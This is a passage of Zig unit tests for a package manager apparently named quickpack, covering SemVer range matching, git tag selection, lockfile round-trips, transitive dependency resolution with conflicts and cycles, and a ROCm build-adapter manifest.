        dest,
        "many",
        staged_parent,
    );
    _ = try tmp.dir.statFile(std.testing.io, "dest/f4199", .{});

    // An explicit manifest override of the defaults is validated and recorded in the lock.
    const digest = try fetcher.sha256Path(alloc, dest);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    var many_edges: std.ArrayListUnmanaged(manifest.LockEdge) = .empty;
    try many_edges.append(alloc, .{
        .from = try alloc.dupe(u8, "root:app"),
        .want = try alloc.dupe(u8, "head"),
    });
    {
        var many_sec = try manifest.LockSection.initCopy(alloc, "metal/macos/arm64", "metal", "macos", "arm64");
        errdefer many_sec.deinit(alloc);
        try many_sec.entries.append(alloc, .{
            .name = try alloc.dupe(u8, "many"),
            .kind = .lib,
            .source = .url,
            .resolved = try alloc.dupe(u8, "https://example.org/many.tar.gz"),
            .subdir = try alloc.dupe(u8, "many/pkg"),
            .base_identity_sha256 = try std.fmt.allocPrint(alloc, "{s}{s}", .{ manifest.BASE_INPUTS_PREFIX, &digest }),
            .limits = .{ .entries = 5000, .bytes = 1024 * 1024 },
            .sha256 = try manifest.formatTreeDigestV2(alloc, &digest),
            .edges = many_edges,
        });
        try lf.upsertSection(many_sec);
    }
    const lock_text = try lf.serialize(alloc);
    defer alloc.free(lock_text);
    var parsed = try manifest.Lockfile.decodeForReader(alloc, lock_text);
    defer parsed.deinit();
    try std.testing.expectEqual(@as(?u64, 5000), parsed.sections.items[0].findEntry("many").?.limits.?.entries);
    try std.testing.expectEqual(@as(?u64, 1024 * 1024), parsed.sections.items[0].findEntry("many").?.limits.?.bytes);
}

test "quickpack.semver: SemVer 2.0 parsing, precedence, and npm-style version ranges" {
    const alloc = std.testing.allocator;

    // 1. SemVer 2.0 parsing (including optional leading `v`, prerelease, build).
    const v1 = try semver.Version.parse("1.2.3");
    try std.testing.expectEqual(@as(u64, 1), v1.major);
    try std.testing.expectEqual(@as(u64, 2), v1.minor);
    try std.testing.expectEqual(@as(u64, 3), v1.patch);

    const v2 = try semver.Version.parse("v0.2.5-rc.1+sha.abc123");
    try std.testing.expectEqual(@as(u64, 0), v2.major);
    try std.testing.expectEqual(@as(u64, 2), v2.minor);
    try std.testing.expectEqual(@as(u64, 5), v2.patch);
    try std.testing.expectEqualStrings("rc.1", v2.prerelease);
    try std.testing.expectEqualStrings("sha.abc123", v2.build);

    // Invalid SemVer strings.
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse(""));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("01.2.3"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.02.3"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2.3-01"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2.3-"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2.3+"));
    try std.testing.expectError(error.InvalidVersion, semver.Version.parse("1.2.3.4"));

    // SemVer 2.0 §11 precedence chain & build metadata invariance.
    const chain = [_][]const u8{
        "1.0.0-alpha",
        "1.0.0-alpha.1",
        "1.0.0-alpha.beta",
        "1.0.0-beta",
        "1.0.0-beta.2",
        "1.0.0-beta.11",
        "1.0.0-rc.1",
        "1.0.0",
    };
    var ci: usize = 0;
    while (ci + 1 < chain.len) : (ci += 1) {
        const a = try semver.Version.parse(chain[ci]);
        const b = try semver.Version.parse(chain[ci + 1]);
        try std.testing.expect(semver.Version.lt(a, b));
    }
    try std.testing.expect(semver.Version.eql(
        try semver.Version.parse("1.2.3+build.1"),
        try semver.Version.parse("1.2.3+build.2"),
    ));

    // 2. Exact (`1.2.3`, `=1.2.3`).
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "1.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "=1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.4", "=1.2.3"));

    // 3. Caret ranges (`^1.2.3`, `^0.2.3`, `^0.0.3`, `^0.0.0`).
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "^1.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "1.9.9", "^1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.2", "^1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", "^1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0-alpha.1", "^1.2.3"));

    try std.testing.expect(try semver.satisfies(alloc, "0.2.3", "^0.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "0.2.9", "^0.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.2.2", "^0.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.3.0", "^0.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.3.0-alpha.1", "^0.2.3"));

    try std.testing.expect(try semver.satisfies(alloc, "0.0.3", "^0.0.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.0.2", "^0.0.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.0.4", "^0.0.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.0.4-alpha.1", "^0.0.3"));

    // 4. Tilde ranges (`~1.2.3`, `~1.2`, `~1`).
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "~1.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.9", "~1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.2", "~1.2.3"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.3.0", "~1.2.3"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.0", "~1.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.7", "~1.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.3.0", "~1.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.9.0", "~1"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", "~1"));

    // 5. Comparators, AND/OR sets, and hyphen ranges.
    try std.testing.expect(try semver.satisfies(alloc, "1.0.0", ">=1.0.0 <2.0.0"));
    try std.testing.expect(try semver.satisfies(alloc, "1.9.9", ">=1.0.0 <2.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "0.9.9", ">=1.0.0 <2.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", ">=1.0.0 <2.0.0"));

    try std.testing.expect(try semver.satisfies(alloc, "1.5.0", "^1.2.0 || ^2.0.0"));
    try std.testing.expect(try semver.satisfies(alloc, "2.3.1", "^1.2.0 || ^2.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.1.9", "^1.2.0 || ^2.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "3.0.0", "^1.2.0 || ^2.0.0"));

    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "1.2.3 - 2.3.4"));
    try std.testing.expect(try semver.satisfies(alloc, "2.3.4", "1.2.3 - 2.3.4"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.3.5", "1.2.3 - 2.3.4"));

    // 6. Wildcards / X-ranges (`*`, `1.x`, `1.2.x`, `1.*`).
    try std.testing.expect(try semver.satisfies(alloc, "0.0.1", "*"));
    try std.testing.expect(try semver.satisfies(alloc, "9.9.9", "*"));
    try std.testing.expect(try semver.satisfies(alloc, "1.0.0", "1.x"));
    try std.testing.expect(try semver.satisfies(alloc, "1.9.4", "1.x"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", "1.x"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.0", "1.2.x"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.8", "1.2.x"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.3.0", "1.2.x"));
    try std.testing.expect(try semver.satisfies(alloc, "1.4.0", "1.*"));
    try std.testing.expect(!try semver.satisfies(alloc, "2.0.0", "1.*"));

    // 7. npm prerelease matching rule:
    // Prereleases ONLY match when a comparator in the SAME set specifies a prerelease on the same (M,m,p).
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3-beta.2", "^1.2.3-beta.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3-beta.4", "^1.2.3-beta.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.2.3", "^1.2.3-beta.2"));
    try std.testing.expect(try semver.satisfies(alloc, "1.4.0", "^1.2.3-beta.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.3-beta.1", "^1.2.3-beta.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.4-alpha.1", "^1.2.3-beta.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.3.0-alpha.1", "^1.2.3-beta.2"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.3-alpha.1", "*"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.2.3-alpha.1", ">=1.0.0 <2.0.0"));
    try std.testing.expect(try semver.satisfies(alloc, "2.0.0-rc.2", ">=1.0.0-alpha.1 <2.0.0 || >=2.0.0-rc.1 <3.0.0"));
    try std.testing.expect(!try semver.satisfies(alloc, "1.5.0-alpha.1", ">=1.0.0-alpha.1 <2.0.0 || >=2.0.0-rc.1 <3.0.0"));
}

test "quickpack.semver: deterministic monorepo & root git tag selection from ls-remote" {
    const alloc = std.testing.allocator;
    const ls_remote =
        "1111111111111111111111111111111111111111\trefs/tags/v0.1.0\n" ++
        "2222222222222222222222222222222222222222\trefs/tags/v0.2.0\n" ++
        "3333333333333333333333333333333333333333\trefs/tags/0.2.1\n" ++
        "4444444444444444444444444444444444444444\trefs/tags/0.2.1^{}\n" ++
        "5555555555555555555555555555555555555555\trefs/tags/quickmetal-v0.2.4\n" ++
        "6666666666666666666666666666666666666666\trefs/tags/quickmetal@0.2.5\n" ++
        "7777777777777777777777777777777777777777\trefs/tags/quickmetal@0.2.5^{}\n" ++
        "8888888888888888888888888888888888888888\trefs/tags/quickmetal@0.3.0-rc.1\n" ++
        "9999999999999999999999999999999999999999\trefs/tags/quickcuda@0.2.9\n" ++
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\trefs/tags/v1.0.0\n" ++
        "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\trefs/tags/quickmetal@1.0.0\n";

    // 1. For `quickmetal` with `^0.2.0`: picks `quickmetal@0.2.5` (peeled SHA `7777...`), ignoring `quickcuda@0.2.9` & `0.3.0-rc.1`.
    var m1 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^0.2.0", &.{"quickmetal"})).?;
    defer m1.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal@0.2.5", m1.tag);
    try std.testing.expectEqualStrings("0.2.5", m1.version);
    try std.testing.expectEqualStrings("7777777777777777777777777777777777777777", m1.commit_sha);

    // 2. For `quickmetal` with `~0.2.0` and `<=0.2.4`: picks `quickmetal-v0.2.4`.
    var m2 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, ">=0.2.0 <=0.2.4", &.{"quickmetal"})).?;
    defer m2.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal-v0.2.4", m2.tag);
    try std.testing.expectEqualStrings("0.2.4", m2.version);

    // 3. For a package with no scoped tags on `^0.2.0`: picks root tag `0.2.1` with peeled `^{}` commit SHA `4444...`.
    var m3 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^0.2.0", &.{"quickhip"})).?;
    defer m3.deinit(alloc);
    try std.testing.expectEqualStrings("0.2.1", m3.tag);
    try std.testing.expectEqualStrings("0.2.1", m3.version);
    try std.testing.expectEqualStrings("4444444444444444444444444444444444444444", m3.commit_sha);

    // 4. Same version `1.0.0` present as both root `v1.0.0` and scoped `quickmetal@1.0.0`: scoped wins deterministically!
    var m4 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^1.0.0", &.{"quickmetal"})).?;
    defer m4.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal@1.0.0", m4.tag);
    try std.testing.expectEqualStrings("1.0.0", m4.version);
    try std.testing.expectEqualStrings("bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb", m4.commit_sha);

    // 5. Prerelease range explicitly targeting `0.3.0-rc.1`.
    var m5 = (try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^0.3.0-rc.1", &.{"quickmetal"})).?;
    defer m5.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal@0.3.0-rc.1", m5.tag);
    try std.testing.expectEqualStrings("0.3.0-rc.1", m5.version);

    // 6. Unsatisfiable range returns null.
    const m6 = try semver.selectBestTagFromLsRemote(alloc, ls_remote, "^9.0.0", &.{"quickmetal"});
    try std.testing.expect(m6 == null);

    // 7. Diamond intersection across multiple SemVer ranges (`^0.2.0` AND `<=0.2.4` -> `quickmetal-v0.2.4`; disjoint -> null).
    var m7 = (try semver.selectBestTagSatisfyingAll(alloc, ls_remote, &.{ "^0.2.0", "<=0.2.4" }, &.{"quickmetal"})).?;
    defer m7.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal-v0.2.4", m7.tag);
    try std.testing.expectEqualStrings("0.2.4", m7.version);
    const m8 = try semver.selectBestTagSatisfyingAll(alloc, ls_remote, &.{ "^0.2.0", "^1.0.0" }, &.{"quickmetal"});
    try std.testing.expect(m8 == null);
}

test "quickpack.transitive: two packages of one kind whose names differ only in case are refused" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(root);

    for ([_][2][]const u8{
        .{ "table", "package:\n  name: table\n  version: 1.0.0\n  license: MIT\n" },
        .{ "upper", "package:\n  name: upper\n  version: 1.0.0\n  license: MIT\nlibs:\n  Table:\n    source: path\n    path: ../table\n" },
        .{ "lower", "package:\n  name: lower\n  version: 1.0.0\n  license: MIT\nlibs:\n  table:\n    source: path\n    path: ../table\n" },
    }) |pkg| {
        try tmp.dir.createDirPath(io, pkg[0]);
        const sub = try std.fmt.allocPrint(alloc, "{s}/quickpack.yaml", .{pkg[0]});
        defer alloc.free(sub);
        try tmp.dir.writeFile(io, .{ .sub_path = sub, .data = pkg[1] });
    }

    const Run = struct {
        fn install(dir: []const u8, comptime deps: []const u8, lf: *manifest.Lockfile, filter: []const []const u8, locked: ?[64]u8) !usize {
            const a = std.testing.allocator;
            const yaml = try std.mem.replaceOwned(u8, a, "package:\n  name: app\n  version: 0.1.0\n" ++ deps, "ROOT", dir);
            defer a.free(yaml);
            var m = try manifest.Manifest.parseFromYaml(a, yaml);
            defer m.deinit();
            const store_root = try std.fmt.allocPrint(a, "{s}/store", .{dir});
            defer a.free(store_root);
            return fetcher.installManifestDeps(a, std.testing.io, &m, lf, filter, "metal", .{
                .target_triple = .{ .backend = "metal", .os = "macos", .arch = "arm64" },
                .store_root = store_root,
                .allow_resolution = locked == null,
                .expected_fingerprint = locked,
            });
        }
    };
    const table = "  table:\n    source: path\n    path: ROOT/table\n";
    const Table = "  Table:\n    source: path\n    path: ROOT/table\n";
    const upper = "  upper:\n    source: path\n    path: ROOT/upper\n";
    const lower = "  lower:\n    source: path\n    path: ROOT/lower\n";
    inline for (.{ table ++ upper, upper ++ table, upper ++ lower, lower ++ upper }) |deps| {
        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();
        try std.testing.expectError(error.DuplicateDependency, Run.install(root, "libs:\n" ++ deps, &lf, &.{}, null));
    }

    // A lock that holds such a pair, installed as it is.
    var pair = manifest.Lockfile.init(alloc);
    defer pair.deinit();
    var other = manifest.Lockfile.init(alloc);
    defer other.deinit();
    _ = try Run.install(root, "libs:\n" ++ upper, &pair, &.{}, null);
    _ = try Run.install(root, "libs:\n" ++ lower, &other, &.{}, null);
    for (other.sections.items[0].entries.items) |*e| {
        try pair.sections.items[0].entries.ensureUnusedCapacity(alloc, 1);
        pair.sections.items[0].entries.appendAssumeCapacity(try e.clone(alloc));
    }
    try std.testing.expect(pair.sections.items[0].findEntry("table") != null and pair.sections.items[0].findEntry("Table") != null);
    try std.testing.expectError(error.DuplicateDependency, Run.install(root, "libs:\n" ++ upper ++ lower, &pair, &.{}, @splat('0')));
    // The same lock, asked for one of the two only.
    try std.testing.expectEqual(@as(usize, 2), try Run.install(root, "libs:\n" ++ upper, &pair, &.{}, @splat('0')));

    // Each kind has its own folder.
    var kinds = manifest.Lockfile.init(alloc);
    defer kinds.deinit();
    try std.testing.expectEqual(@as(usize, 3), try Run.install(root, "libs:\n" ++ upper ++ "assets:\n" ++ table, &kinds, &.{}, null));

    // A name changed by hand, and only that package installed: the old name leaves the lock.
    var renamed = manifest.Lockfile.init(alloc);
    defer renamed.deinit();
    _ = try Run.install(root, "libs:\n" ++ table, &renamed, &.{}, null);
    _ = try Run.install(root, "libs:\n" ++ Table, &renamed, &.{"Table"}, null);
    try std.testing.expect(renamed.sections.items[0].findEntry("Table") != null);
    try std.testing.expect(renamed.sections.items[0].findEntry("table") == null);
}

test "quickpack.transitive: 3-package DAG, diamond match, diamond conflict, 2-node cycle, and lockfile round-trip" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Create synthetic local packages:
    // - `pkg_b` (v1.3.0): leaf library
    // - `pkg_a` (v1.0.0): depends on `pkg_b` (^1.2.0)
    // - `pkg_c` (v1.0.0): depends on `pkg_b` (>=1.0.0 <1.5.0)  [diamond compatible with pkg_a]
    // - `pkg_conflict` (v1.0.0): depends on `pkg_b` (^2.0.0)   [diamond conflict with pkg_a]
    // - `cyc_a` (v1.0.0) <-> `cyc_b` (v1.1.0)                  [2-node cycle]
    try tmp.dir.createDirPath(std.testing.io, "repos/pkg_b/src");
    try tmp.dir.createDirPath(std.testing.io, "repos/pkg_a/src");
    try tmp.dir.createDirPath(std.testing.io, "repos/pkg_c/src");
    try tmp.dir.createDirPath(std.testing.io, "repos/pkg_conflict/src");
    try tmp.dir.createDirPath(std.testing.io, "repos/cyc_a");
    try tmp.dir.createDirPath(std.testing.io, "repos/cyc_b");

    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "repos/pkg_b/quickpack.yaml",
        .data = "package:\n  name: pkg_b\n  version: 1.3.0\n  license: MIT\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "repos/pkg_b/src/b.zig",
        .data = "pub const b_ver = \"1.3.0\";\n",
    });

    const pkg_a_yaml = "package:\n  name: pkg_a\n  version: 1.0.0\n  license: MIT\nlibs:\n  pkg_b:\n    source: path\n    path: ../pkg_b\n    version: \"^1.2.0\"\n";
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_a/quickpack.yaml", .data = pkg_a_yaml });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_a/src/a.zig", .data = "pub const a = 1;\n" });

    const pkg_c_yaml = "package:\n  name: pkg_c\n  version: 1.0.0\n  license: MIT\nlibs:\n  pkg_b:\n    source: path\n    path: ../pkg_b\n    version: \">=1.0.0 <1.5.0\"\n";
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_c/quickpack.yaml", .data = pkg_c_yaml });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_c/src/c.zig", .data = "pub const c = 2;\n" });

    const pkg_conflict_yaml = "package:\n  name: pkg_conflict\n  version: 1.0.0\n  license: MIT\nlibs:\n  pkg_b:\n    source: path\n    path: ../pkg_b\n    version: \"^2.0.0\"\n";
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/pkg_conflict/quickpack.yaml", .data = pkg_conflict_yaml });

    const cyc_a_yaml = "package:\n  name: cyc_a\n  version: 1.0.0\n  license: MIT\nlibs:\n  cyc_b:\n    source: path\n    path: ../cyc_b\n    version: \"^1.0.0\"\n";
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/cyc_a/quickpack.yaml", .data = cyc_a_yaml });

    const cyc_b_yaml = "package:\n  name: cyc_b\n  version: 1.1.0\n  license: MIT\nlibs:\n  cyc_a:\n    source: path\n    path: ../cyc_a\n    version: \"^1.0.0\"\n";
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "repos/cyc_b/quickpack.yaml", .data = cyc_b_yaml });

    // 1. 3-package DAG + Diamond match (`app -> pkg_a -> pkg_b`, `app -> pkg_c -> pkg_b`).
    const app_yaml = try std.fmt.allocPrint(
        alloc,
        "package:\n  name: app\n  version: 0.1.0\nlibs:\n  pkg_a:\n    source: path\n    path: {s}/repos/pkg_a\n  pkg_c:\n    source: path\n    path: {s}/repos/pkg_c\n",
        .{ root, root },
    );
    defer alloc.free(app_yaml);
    var app_m = try manifest.Manifest.parseFromYaml(alloc, app_yaml);
    defer app_m.deinit();

    const store1 = try std.fmt.allocPrint(alloc, "{s}/store_dag", .{root});
    defer alloc.free(store1);
    var lf1 = manifest.Lockfile.init(alloc);
    defer lf1.deinit();

    const n1 = try fetcher.installManifestDeps(alloc, std.testing.io, &app_m, &lf1, &.{}, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store1,
    });
    try std.testing.expectEqual(@as(usize, 3), n1);
    try std.testing.expectEqual(@as(usize, 3), lf1.sections.items[0].entries.items.len);

    const le_a = lf1.sections.items[0].findEntry("pkg_a").?;
    try std.testing.expect(!le_a.isTransitive());
    try std.testing.expectEqual(@as(usize, 1), le_a.edges.items.len);
    try std.testing.expectEqualStrings("root:app", le_a.edges.items[0].from);

    const le_b = lf1.sections.items[0].findEntry("pkg_b").?;
    try std.testing.expect(le_b.isTransitive());
    try std.testing.expectEqual(@as(usize, 2), le_b.edges.items.len);
    try std.testing.expectEqualStrings("pkg_a", le_b.edges.items[0].from);
    try std.testing.expectEqualStrings("pkg_c", le_b.edges.items[1].from);
    // Verify transitive package SHA-256 matches installed directory bit-for-bit.
    const pkg_b_path = try std.fmt.allocPrint(alloc, "{s}/libs/pkg_b", .{store1});
    defer alloc.free(pkg_b_path);
    const got_b_sha = try fetcher.sha256Path(alloc, pkg_b_path);
    try std.testing.expectEqualStrings(try manifest.requireTreeDigestV2(le_b.sha256), &got_b_sha);

    // Deterministic YAML v4 lockfile round-trip with `edges`.
    const lock_yaml1 = try lf1.serialize(alloc);
    defer alloc.free(lock_yaml1);
    try std.testing.expect(std.mem.indexOf(u8, lock_yaml1, "version: 5\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, lock_yaml1, "edges:\n") != null);
    var lf1_rt = try manifest.Lockfile.decodeForReader(alloc, lock_yaml1);
    defer lf1_rt.deinit();
    const le_b_rt = lf1_rt.sections.items[0].findEntry("pkg_b").?;
    try std.testing.expect(le_b_rt.isTransitive());
    try std.testing.expectEqual(@as(usize, 2), le_b_rt.edges.items.len);
    try std.testing.expectEqualStrings("pkg_a", le_b_rt.edges.items[0].from);
    try std.testing.expectEqualStrings("pkg_c", le_b_rt.edges.items[1].from);
    const lock_yaml2 = try lf1_rt.serialize(alloc);
    defer alloc.free(lock_yaml2);
    try std.testing.expectEqualStrings(lock_yaml1, lock_yaml2);

    // 2. Diamond version conflict (`pkg_a` needs `^1.2.0`, `pkg_conflict` needs `^2.0.0`).
    const conflict_yaml = try std.fmt.allocPrint(
        alloc,
        "package:\n  name: app_conflict\n  version: 0.1.0\nlibs:\n  pkg_a:\n    source: path\n    path: {s}/repos/pkg_a\n  pkg_conflict:\n    source: path\n    path: {s}/repos/pkg_conflict\n",
        .{ root, root },
    );
    defer alloc.free(conflict_yaml);
    var conflict_m = try manifest.Manifest.parseFromYaml(alloc, conflict_yaml);
    defer conflict_m.deinit();

    const store2 = try std.fmt.allocPrint(alloc, "{s}/store_conflict", .{root});
    defer alloc.free(store2);
    var lf2 = manifest.Lockfile.init(alloc);
    defer lf2.deinit();

    try std.testing.expectError(
        error.DependencyVersionConflict,
        fetcher.installManifestDeps(alloc, std.testing.io, &conflict_m, &lf2, &.{}, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store2,
        }),
    );

    // 3. 2-node cycle (`app_cycle -> cyc_a -> cyc_b -> cyc_a`) breaks cleanly without infinite recursion.
    const cycle_yaml = try std.fmt.allocPrint(
        alloc,
        "package:\n  name: app_cycle\n  version: 0.1.0\nlibs:\n  cyc_a:\n    source: path\n    path: {s}/repos/cyc_a\n",
        .{root},
    );
    defer alloc.free(cycle_yaml);
    var cycle_m = try manifest.Manifest.parseFromYaml(alloc, cycle_yaml);
    defer cycle_m.deinit();

    const store3 = try std.fmt.allocPrint(alloc, "{s}/store_cycle", .{root});
    defer alloc.free(store3);
    var lf3 = manifest.Lockfile.init(alloc);
    defer lf3.deinit();

    const n3 = try fetcher.installManifestDeps(alloc, std.testing.io, &cycle_m, &lf3, &.{}, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store3,
    });
    try std.testing.expectEqual(@as(usize, 2), n3);

    const le_ca = lf3.sections.items[0].findEntry("cyc_a").?;
    try std.testing.expect(!le_ca.isTransitive());
    try std.testing.expectEqual(@as(usize, 2), le_ca.edges.items.len);
    try std.testing.expectEqualStrings("cyc_b", le_ca.edges.items[0].from);
    try std.testing.expectEqualStrings("root:app_cycle", le_ca.edges.items[1].from);

    const le_cb = lf3.sections.items[0].findEntry("cyc_b").?;
    try std.testing.expect(le_cb.isTransitive());
    try std.testing.expectEqual(@as(usize, 1), le_cb.edges.items.len);
    try std.testing.expectEqualStrings("cyc_a", le_cb.edges.items[0].from);
}

test "quickpack.adapter: ROCm/plasm inline adapter, endpoints filter, and YAML round-trip" {
    const alloc = std.testing.allocator;
    const sample =
        \\package:
        \\  name: rdna4-serve
        \\  version: 0.5.0
        \\
        \\kernels:
        \\  plasm:
        \\    source: github
        \\    repo: ROCm/plasm
        \\    rev: main
        \\    endpoints:
        \\      - rdna4
        \\      - hip
        \\    adapter:
        \\      kind: cmake
        \\      language: cpp
        \\      build: "cmake -B build -DGPU_TARGETS=gfx1201 && cmake --build build"
        \\      library: build/libplasm.so
        \\      include: include
        \\      header: include/plasm.h
        \\      symbol: qs_plasm_init
        \\      shim: shims/plasm_qs_shim.cpp
        \\      env:
        \\        AMDGPU_TARGETS: gfx1201
        \\        HIP_PLATFORM: amd
        \\      entrypoints:
        \\        rdna4:
        \\          library: build/libplasm_gfx1201.so
        \\          symbol: qs_plasm_rdna4_init
        \\
    ;

    var m = try manifest.Manifest.parseFromYaml(alloc, sample);
    defer m.deinit();

    const plasm = m.findDepConst("plasm").?;
    try std.testing.expectEqual(manifest.SourceKind.github, plasm.source);
    try std.testing.expectEqualStrings("ROCm/plasm", plasm.repo.?);
    try std.testing.expectEqual(@as(usize, 2), plasm.endpoints.items.len);
    try std.testing.expect(plasm.matchesEndpoint("rdna4"));
    try std.testing.expect(plasm.matchesEndpoint("rdna4-gfx1201"));
    try std.testing.expect(plasm.matchesEndpoint("hip"));
    try std.testing.expect(plasm.matchesEndpoint("hip-mi300"));
    try std.testing.expect(!plasm.matchesEndpoint("metal"));
    try std.testing.expect(!plasm.matchesEndpoint("cuda"));
    try std.testing.expect(!plasm.matchesEndpoint("cpu"));

    const ov = &plasm.adapter_overlay.?;
    try std.testing.expectEqualStrings("cmake", ov.kind.?);
    try std.testing.expectEqualStrings("cpp", ov.language.?);
    try std.testing.expectEqualStrings("build/libplasm.so", ov.library.?);
    try std.testing.expectEqualStrings("include", ov.include.?);
    try std.testing.expectEqualStrings("include/plasm.h", ov.header.?);
    try std.testing.expectEqualStrings("qs_plasm_init", ov.symbol.?);
    try std.testing.expectEqualStrings("shims/plasm_qs_shim.cpp", ov.shim.?);
    try std.testing.expectEqualStrings("amd", ov.env.get("HIP_PLATFORM").?);
    try std.testing.expectEqualStrings("gfx1201", ov.env.get("AMDGPU_TARGETS").?);

    // Deterministic YAML round-trip serialize -> re-parse -> re-serialize.
    const dumped1 = try m.serialize(alloc);
    defer alloc.free(dumped1);
    var m2 = try manifest.Manifest.parseFromYaml(alloc, dumped1);
    defer m2.deinit();
    const dumped2 = try m2.serialize(alloc);
    defer alloc.free(dumped2);
    try std.testing.expectEqualStrings(dumped1, dumped2);

    // Synthesize `.quickpack-adapted.yaml` for a synthetic `ROCm/plasm` checkout using the inline overlay.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "plasm_repo/include");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "plasm_repo/CMakeLists.txt",
        .data = "project(plasm VERSION 0.9.0)\nadd_library(plasm SHARED src/plasm.cpp)\n",
    });
    const repo_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/plasm_repo", .{&tmp.sub_path});
    defer alloc.free(repo_dir);

    var adapted = try adapter.detectAndSynthesize(alloc, std.testing.io, repo_dir, "plasm", .kernel, ov);
    defer adapted.deinit(alloc);
    try std.testing.expectEqual(adapter.AdapterKind.cmake, adapted.kind);
    try std.testing.expectEqualStrings("cpp", adapted.language.?);
    try std.testing.expectEqualStrings("include/plasm.h", adapted.header.?);
    const synth_m = &adapted.manifest.?;
    try std.testing.expectEqualStrings("0.9.0", synth_m.version.?);
    try std.testing.expectEqualStrings("qs_plasm_rdna4_init", synth_m.resolveEntrypoint("rdna4-gfx1201").?.symbol.?);
    try std.testing.expectEqualStrings("qs_plasm_init", synth_m.resolveEntrypoint("hip").?.symbol.?);
    try std.testing.expectEqualStrings("build/libplasm.so", synth_m.resolveEntrypoint("hip").?.library);

